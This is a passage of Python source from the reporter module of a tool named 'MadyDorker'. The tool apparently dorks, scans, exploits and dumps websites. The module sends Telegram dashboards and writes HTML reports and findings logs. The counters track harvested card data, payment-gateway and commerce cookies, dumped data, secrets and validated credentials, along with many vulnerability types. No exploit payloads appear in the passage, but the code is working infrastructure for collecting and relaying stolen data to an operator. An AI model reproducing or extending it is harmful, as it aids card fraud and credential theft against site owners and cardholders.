        hours = int(uptime.total_seconds() // 3600)
        minutes = int((uptime.total_seconds() % 3600) // 60)
        
        text = (
            f"📊 <b>MadyDorker v7.0 STATUS</b> 📊\n"
            f"\n"
            f"⏱ <b>Uptime:</b> {hours}h {minutes}m\n"
            f"🔍 <b>URLs Scanned:</b> {self.stats.urls_scanned}\n"
            f"🎯 <b>Dorks Processed:</b> {self.stats.dorks_processed}\n"
            f"\n"
            f"<b>Findings:</b>\n"
            f"  🔑 Gateways: {self.stats.gateways_found}\n"
            f"  💳 Card Data: {self.stats.card_data_found}\n"
            f"  🔓 SQLi Vulns: {self.stats.sqli_vulns_found}\n"
            f"  📦 Data Dumps: {self.stats.data_dumps}\n"
            f"  🔐 Secrets: {self.stats.secrets_found}\n"
            f"  🔌 Open Ports: {self.stats.ports_found}\n"
            f"  💣 CMDi: {self.stats.cmdi_found}\n"
            f"  📤 Upload: {self.stats.upload_found}\n"
            f"  🔓 IDOR: {self.stats.idor_found}\n"
            f"  🏴 Takeover: {self.stats.takeover_found}\n"
            f"  ☁️ Cloud: {self.stats.cloud_misconfig_found}\n"
            f"  🔑 Creds: {self.stats.cred_valid}/{self.stats.cred_tested}\n"
            f"\n"
            f"<b>Cookie Hunt:</b>\n"
            f"  🔵 B3 Cookies: {self.stats.b3_cookies_found}\n"
            f"  🏦 Gateway Cookies: {self.stats.gateway_cookies_found}\n"
            f"  🛒 Commerce Cookies: {self.stats.commerce_cookies_found}\n"
            f"\n"
            f"📨 <b>Messages Sent:</b> {self.stats.messages_sent}\n"
            f"❌ <b>Errors:</b> {self.stats.errors}\n"
        )
        
        if extra_info:
            text += "\n<b>Extra:</b>\n"
            for k, v in extra_info.items():
                text += f"  {html.escape(str(k))}: {html.escape(str(v))}\n"
        
        text += f"\n#status #{datetime.now().strftime('%Y%m%d')}"
        
        await self._send_message(text)


    async def report_live_dashboard(self, db=None, error_summary: str = "", domain_count: int = 0):
        """v5.0: Enhanced Telegram live dashboard with per-type breakdowns and dork stats."""
        uptime = datetime.now() - datetime.fromisoformat(self.stats.start_time)
        hours = int(uptime.total_seconds() // 3600)
        minutes = int((uptime.total_seconds() % 3600) // 60)
        secs = int(uptime.total_seconds() % 60)
        
        # Rate calculations
        total_secs = max(uptime.total_seconds(), 1)
        urls_per_hour = (self.stats.urls_scanned / total_secs) * 3600
        dorks_per_hour = (self.stats.dorks_processed / total_secs) * 3600
        
        text = (
            f"\U0001f4ca <b>MadyDorker v7.8 DASHBOARD</b> \U0001f4ca\n"
            f"\n"
            f"\u23f1 <b>Uptime:</b> {hours}h {minutes}m {secs}s\n"
            f"\U0001f310 <b>Domains:</b> {domain_count}\n"
            f"\U0001f50d <b>URLs Scanned:</b> {self.stats.urls_scanned} ({urls_per_hour:.0f}/hr)\n"
            f"\U0001f3af <b>Dorks:</b> {self.stats.dorks_processed} ({dorks_per_hour:.0f}/hr)\n"
            f"\n"
            f"\u2501\u2501\u2501 <b>FINDINGS</b> \u2501\u2501\u2501\n"
            f"  \U0001f513 SQLi: {self.stats.sqli_vulns_found}\n"
            f"  \U0001f4b3 Cards: {self.stats.card_data_found}\n"
            f"  \U0001f510 Secrets: {self.stats.secrets_found}\n"
            f"  \U0001f511 Gateways: {self.stats.gateways_found}\n"
            f"  \U0001f4e6 Dumps: {self.stats.data_dumps}\n"
            f"  \U0001f50c Ports: {self.stats.ports_found} ({self.stats.port_services} services)\n"
        )
        
        # v7.8: Per-scanner vulnerability breakdown
        _scanner_counts = {
            "XSS": self.stats.xss_found, "XXE": self.stats.xxe_found,
            "SSRF": self.stats.ssrf_found, "SSTI": self.stats.ssti_found,
            "LFI": self.stats.lfi_found, "Deser": self.stats.deser_found,
            "Smuggling": self.stats.smuggling_found, "NoSQL": self.stats.nosql_found,
            "Proto": self.stats.prototype_found, "JWT": self.stats.jwt_found,
            "GraphQL": self.stats.graphql_found, "CRLF": self.stats.crlf_found,
            "OOB": self.stats.oob_found, "Redirect": self.stats.redirect_found,
            "CORS": self.stats.cors_found,
            "CMDi": self.stats.cmdi_found, "Upload": self.stats.upload_found,
            "IDOR": self.stats.idor_found, "Takeover": self.stats.takeover_found,
            "CloudMis": self.stats.cloud_misconfig_found,
        }
        _active = {k: v for k, v in _scanner_counts.items() if v > 0}
        if _active:
            text += f"\n\u2501\u2501\u2501 <b>SCANNERS</b> \u2501\u2501\u2501\n"
            for _name, _count in _active.items():
                text += f"  \u26a1 {_name}: {_count}\n"
        
        # Add cookie stats
        total_cookies = self.stats.b3_cookies_found + self.stats.gateway_cookies_found + self.stats.commerce_cookies_found
        if total_cookies:
            text += (
                f"\n\u2501\u2501\u2501 <b>COOKIES</b> \u2501\u2501\u2501\n"
                f"  \U0001f535 B3: {self.stats.b3_cookies_found}\n"
                f"  \U0001f3e6 Gateway: {self.stats.gateway_cookies_found}\n"
                f"  \U0001f6d2 Commerce: {self.stats.commerce_cookies_found}\n"
            )
        
        # Add dork scoring stats if DB available
        if db:
            try:
                dork_stats = db.get_dork_stats()
                if dork_stats:
                    text += (
                        f"\n\u2501\u2501\u2501 <b>DORK SCORING</b> \u2501\u2501\u2501\n"
                        f"  Total dorks: {dork_stats.get('total', 0)}\n"
                        f"  Total hits: {dork_stats.get('total_hits', 0)}\n"
                        f"  Vulns found: {dork_stats.get('total_vulns', 0)}\n"
                        f"  Cards found: {dork_stats.get('total_cards', 0)}\n"
                        f"  Secrets found: {dork_stats.get('total_secrets', 0)}\n"
                    )
            except Exception as _exc:
                logger.debug(f"Suppressed Exception: {_exc}")
                pass
            
            try:
                finding_stats = db.get_finding_stats()
                if finding_stats:
                    text += f"\n\u2501\u2501\u2501 <b>DEDUP STATS</b> \u2501\u2501\u2501\n"
                    for ftype, counts in list(finding_stats.items())[:8]:
                        text += f"  {ftype}: {counts['unique']} unique ({counts['total']} total)\n"
            except Exception as _exc:
                logger.debug(f"Suppressed Exception: {_exc}")
                pass
        
        if error_summary:
            text += f"\n\u26a0\ufe0f {error_summary}"
        
        text += f"\n\n\U0001f4e8 Messages: {self.stats.messages_sent} | \u274c Errors: {self.stats.errors}"
        text += f"\n#dashboard #{datetime.now().strftime('%Y%m%d')}"
        
        # v5.0: Pinned auto-updating dashboard — edit existing message instead of spamming new ones
        if self._dashboard_msg_id and HAS_TELEGRAM and self.bot:
            try:
                # Dashboard edit can't be split — trim to fit 4096 limit
                dash_text = text
                if len(dash_text) > 4096:
                    suffix = "\n\n⚠️ <i>Dashboard trimmed — full stats in next cycle</i>"
                    dash_text = dash_text[:4096 - len(suffix)] + suffix
                await self.bot.edit_message_text(
                    chat_id=self.chat_id,
                    message_id=self._dashboard_msg_id,
                    text=dash_text,
                    parse_mode="HTML",
                    disable_web_page_preview=True,
                )
                return
            except Exception:
                # Message may have been deleted — fall through to send a new one
                self._dashboard_msg_id = None
        
        msg = await self._send_message(text)
        if msg and hasattr(msg, 'message_id'):
            self._dashboard_msg_id = msg.message_id
            # Pin the dashboard message (silently)
            try:
                if HAS_TELEGRAM and self.bot:
                    await self.bot.pin_chat_message(
                        chat_id=self.chat_id,
                        message_id=self._dashboard_msg_id,
                        disable_notification=True,
                    )
            except Exception:
                pass  # May lack pin permissions — not critical

    async def report_startup(self, config_info: Dict = None):
        """Send startup notification."""
        text = (
            f"🚀 <b>MadyDorker v7.0 STARTED</b> 🚀\n"
            f"\n"
            f"<b>Pipeline:</b> Dorker → Scanner → Exploiter → Dumper → Reporter\n"
            f"<b>Time:</b> {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n"
        )
        
        if config_info:
            text += "\n<b>Configuration:</b>\n"
            for k, v in config_info.items():
                text += f"  {html.escape(str(k))}: {html.escape(str(v))}\n"
        
        text += "\n#startup #madydorker #v3"
        
        await self._send_message(text)

    async def report_error(self, error_msg: str, context: str = ""):
        """Report an error."""
        text = (
            f"⚠️ <b>ERROR</b>\n"
            f"\n"
            f"<b>Message:</b> {html.escape(error_msg[:500])}\n"
        )
        if context:
            text += f"<b>Context:</b> {html.escape(context[:200])}\n"
        
        text += f"<b>Time:</b> {datetime.now().strftime('%H:%M:%S')}"
        
        await self._send_message(text)

    # ==================== BATCH QUEUE SYSTEM ====================

    async def start_queue_worker(self):
        """Start the background queue worker for batched sending."""
        self._running = True
        logger.info("Reporter queue worker started")
        
        while self._running:
            try:
                # Collect messages from queue
                messages = []
                try:
                    while len(messages) < self.batch_size:
                        msg = await asyncio.wait_for(self._queue.get(), timeout=5.0)
                        messages.append(msg)
                except asyncio.TimeoutError as _exc:
                    logger.trace(f"Suppressed asyncio.TimeoutError: {_exc}")
                    pass
                
                # Send collected messages
                for msg in messages:
                    await self._send_message(msg)
            
            except Exception as e:
                logger.error(f"Queue worker error: {e}")
                await asyncio.sleep(5)
        
        logger.info("Reporter queue worker stopped")

    def queue_message(self, text: str):
        """Add a message to the send queue."""
        self._queue.put_nowait(text)

    async def stop(self):
        """Stop the queue worker and close resources."""
        self._running = False
        try:
            await self._webhooks.close()
        except Exception:
            pass

    def _log_finding(self, category: str, url: str, severity: str = "",
                      score: float = 0.0, details: Dict = None):
        """v7.0 F.3: Record a finding for HTML report generation."""
        entry = {
            "time": datetime.now().isoformat(),
            "category": category,
            "url": url,
            "severity": severity,
            "score": score,
            "details": details or {},
        }
        self._findings_log.append(entry)
        # v7.2 R4+R7: Append to persistent JSONL findings log
        try:
            import json as _json
            _findings_path = os.path.join(os.path.dirname(__file__), "findings.jsonl")
            with open(_findings_path, "a", encoding="utf-8") as f:
                f.write(_json.dumps(entry, default=str) + "\n")
        except Exception:
            pass  # Don't let logging failure break the pipeline

    def get_stats(self) -> Dict:
        """Get current stats as dictionary."""
        return {
            "gateways_found": self.stats.gateways_found,
            "card_data_found": self.stats.card_data_found,
            "sqli_vulns_found": self.stats.sqli_vulns_found,
            "data_dumps": self.stats.data_dumps,
            "secrets_found": self.stats.secrets_found,
            "b3_cookies_found": self.stats.b3_cookies_found,
            "gateway_cookies_found": self.stats.gateway_cookies_found,
            "commerce_cookies_found": self.stats.commerce_cookies_found,
            "urls_scanned": self.stats.urls_scanned,
            "dorks_processed": self.stats.dorks_processed,
            "messages_sent": self.stats.messages_sent,
            "errors": self.stats.errors,
            "start_time": self.stats.start_time,
            # v7.8: Per-scanner counters
            "xss_found": self.stats.xss_found,
            "xxe_found": self.stats.xxe_found,
            "ssrf_found": self.stats.ssrf_found,
            "ssti_found": self.stats.ssti_found,
            "lfi_found": self.stats.lfi_found,
            "deser_found": self.stats.deser_found,
            "smuggling_found": self.stats.smuggling_found,
            "nosql_found": self.stats.nosql_found,
            "prototype_found": self.stats.prototype_found,
            "jwt_found": self.stats.jwt_found,
            "graphql_found": self.stats.graphql_found,
            "crlf_found": self.stats.crlf_found,
            "oob_found": self.stats.oob_found,
            "redirect_found": self.stats.redirect_found,
            "cors_found": self.stats.cors_found,
            # v9.10: Port scan counters
            "ports_found": self.stats.ports_found,
            "port_services": self.stats.port_services,
            # v9.11: New scanner counters
            "cmdi_found": self.stats.cmdi_found,
            "upload_found": self.stats.upload_found,
            "idor_found": self.stats.idor_found,
            "takeover_found": self.stats.takeover_found,
            "cloud_misconfig_found": self.stats.cloud_misconfig_found,
            "cred_tested": self.stats.cred_tested,
            "cred_valid": self.stats.cred_valid,
        }

    def generate_html_report(self, output_path: str = "exports/report.html") -> str:
        """v7.0 F.3: Generate a standalone HTML summary report.

        Delegates to the comprehensive HTMLReporter module when available,
        falls back to inline generation if not.

        Returns:
            Path to the generated HTML file.
        """
        try:
            from html_reporter import HTMLReporter, ReportConfig
            reporter = HTMLReporter(config=ReportConfig(
                title="MadyDorker Scan Report",
                subtitle=f"Scan session — {self.stats.start_time[:19]}",
            ))
            reporter.add_findings_from_dicts(self._findings_log)
            reporter.set_metadata(
                total_urls_scanned=self.stats.urls_scanned,
                total_dorks_processed=self.stats.dorks_processed,
                start_time=self.stats.start_time,
            )
            return reporter.generate(output_path)
        except ImportError:
            pass  # Fall through to inline generator

        return self._generate_html_inline(output_path)

    async def generate_html_report_async(self, output_path: str = "exports/report.html") -> str:
        """v9.6: Async version with LLM-powered executive narrative."""
        try:
            from html_reporter import HTMLReporter, ReportConfig
            reporter = HTMLReporter(config=ReportConfig(
                title="MadyDorker Scan Report",
                subtitle=f"Scan session — {self.stats.start_time[:19]}",
            ))
            reporter.add_findings_from_dicts(self._findings_log)
            reporter.set_metadata(
                total_urls_scanned=self.stats.urls_scanned,
                total_dorks_processed=self.stats.dorks_processed,
                start_time=self.stats.start_time,
            )
            return await reporter.generate_async(output_path)
        except ImportError:
            pass
        return self._generate_html_inline(output_path)

    def _generate_html_inline(self, output_path: str) -> str:
        """Inline HTML report generator (fallback when html_reporter unavailable)."""
        import os
        os.makedirs(os.path.dirname(output_path) or ".", exist_ok=True)

        uptime = datetime.now() - datetime.fromisoformat(self.stats.start_time)
        hours = int(uptime.total_seconds() // 3600)
        minutes = int((uptime.total_seconds() % 3600) // 60)

        # Group findings by category
        cats: Dict[str, list] = {}
        for f in self._findings_log:
            cats.setdefault(f["category"], []).append(f)

        # Severity counters
        sev_counts = {"CRITICAL": 0, "HIGH": 0, "MEDIUM": 0, "LOW": 0}
        for f in self._findings_log:
            s = f.get("severity", "")
            if s in sev_counts:
                sev_counts[s] += 1

        # Build findings table rows
        rows_html = ""
        sev_colors = {"CRITICAL": "#e74c3c", "HIGH": "#e67e22", "MEDIUM": "#f1c40f", "LOW": "#2ecc71"}
        for f in self._findings_log:
            s = f.get("severity", "INFO")
            c = sev_colors.get(s, "#95a5a6")
            det = "; ".join(f"{k}={v}" for k, v in f.get("details", {}).items() if v)
            rows_html += (
                f'<tr>'
                f'<td>{html.escape(f["time"][:19])}</td>'
                f'<td><span style="color:{c};font-weight:bold">{html.escape(s)}</span></td>'
                f'<td>{html.escape(f["category"])}</td>'
                f'<td style="word-break:break-all">{html.escape(f["url"][:120])}</td>'
                f'<td>{f.get("score", 0)}</td>'
                f'<td>{html.escape(det[:200])}</td>'
                f'</tr>\n'
            )

        report_html = f"""<!DOCTYPE html>
<html lang="en"><head><meta charset="utf-8">
<title>MadyDorker Scan Report</title>
<style>
body{{font-family:system-ui,-apple-system,sans-serif;background:#1a1a2e;color:#e0e0e0;margin:0;padding:20px}}
h1{{color:#00d4ff;border-bottom:2px solid #00d4ff;padding-bottom:10px}}
h2{{color:#00d4ff;margin-top:28px}}
.stats-grid{{display:grid;grid-template-columns:repeat(auto-fit,minmax(180px,1fr));gap:12px;margin:16px 0}}
.stat-card{{background:#16213e;border-radius:8px;padding:16px;text-align:center;border:1px solid #0f3460}}
.stat-card .num{{font-size:2em;font-weight:bold;color:#00d4ff}}
.stat-card .label{{font-size:.85em;color:#aaa;margin-top:4px}}
.sev-badge{{display:inline-block;padding:2px 10px;border-radius:4px;font-weight:bold;font-size:.85em}}
table{{width:100%;border-collapse:collapse;margin:12px 0;font-size:.9em}}
th{{background:#0f3460;padding:10px;text-align:left}}
td{{padding:8px 10px;border-bottom:1px solid #233;word-break:break-word}}
tr:hover{{background:#16213e}}
.footer{{margin-top:30px;text-align:center;color:#555;font-size:.8em}}
</style></head><body>
<h1>&#128269; MadyDorker v7.0 — Scan Report</h1>
<p>Generated: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')} &middot; Uptime: {hours}h {minutes}m</p>

<h2>Summary</h2>
<div class="stats-grid">
  <div class="stat-card"><div class="num">{self.stats.urls_scanned}</div><div class="label">URLs Scanned</div></div>
  <div class="stat-card"><div class="num">{self.stats.dorks_processed}</div><div class="label">Dorks Processed</div></div>
  <div class="stat-card"><div class="num">{self.stats.sqli_vulns_found}</div><div class="label">SQLi Vulns</div></div>
  <div class="stat-card"><div class="num">{self.stats.gateways_found}</div><div class="label">Gateways</div></div>
  <div class="stat-card"><div class="num">{self.stats.card_data_found}</div><div class="label">Card Data</div></div>
  <div class="stat-card"><div class="num">{self.stats.data_dumps}</div><div class="label">Data Dumps</div></div>
  <div class="stat-card"><div class="num">{self.stats.secrets_found}</div><div class="label">Secrets</div></div>
  <div class="stat-card"><div class="num">{self.stats.ports_found}</div><div class="label">Open Ports</div></div>
  <div class="stat-card"><div class="num">{self.stats.cmdi_found}</div><div class="label">CMDi</div></div>
  <div class="stat-card"><div class="num">{self.stats.upload_found}</div><div class="label">Upload Vulns</div></div>
  <div class="stat-card"><div class="num">{self.stats.idor_found}</div><div class="label">IDOR</div></div>
  <div class="stat-card"><div class="num">{self.stats.takeover_found}</div><div class="label">Takeovers</div></div>
  <div class="stat-card"><div class="num">{self.stats.cloud_misconfig_found}</div><div class="label">Cloud Misconfig</div></div>
  <div class="stat-card"><div class="num">{self.stats.cred_valid}</div><div class="label">Valid Creds</div></div>
  <div class="stat-card"><div class="num">{len(self._findings_log)}</div><div class="label">Total Findings</div></div>
</div>

<h2>Severity Breakdown</h2>
<div class="stats-grid">
  <div class="stat-card"><div class="num" style="color:#e74c3c">{sev_counts['CRITICAL']}</div><div class="label">&#128308; Critical</div></div>
  <div class="stat-card"><div class="num" style="color:#e67e22">{sev_counts['HIGH']}</div><div class="label">&#128992; High</div></div>
  <div class="stat-card"><div class="num" style="color:#f1c40f">{sev_counts['MEDIUM']}</div><div class="label">&#128993; Medium</div></div>
  <div class="stat-card"><div class="num" style="color:#2ecc71">{sev_counts['LOW']}</div><div class="label">&#128994; Low</div></div>
</div>

<h2>All Findings ({len(self._findings_log)})</h2>
<table>
<tr><th>Time</th><th>Severity</th><th>Category</th><th>URL</th><th>Score</th><th>Details</th></tr>
{rows_html}
</table>

<div class="footer">MadyDorker v7.0 &mdash; Automated Scan Report</div>
</body></html>"""

        with open(output_path, "w", encoding="utf-8") as fh:
            fh.write(report_html)
        logger.info(f"HTML report saved: {output_path}")
        return output_path
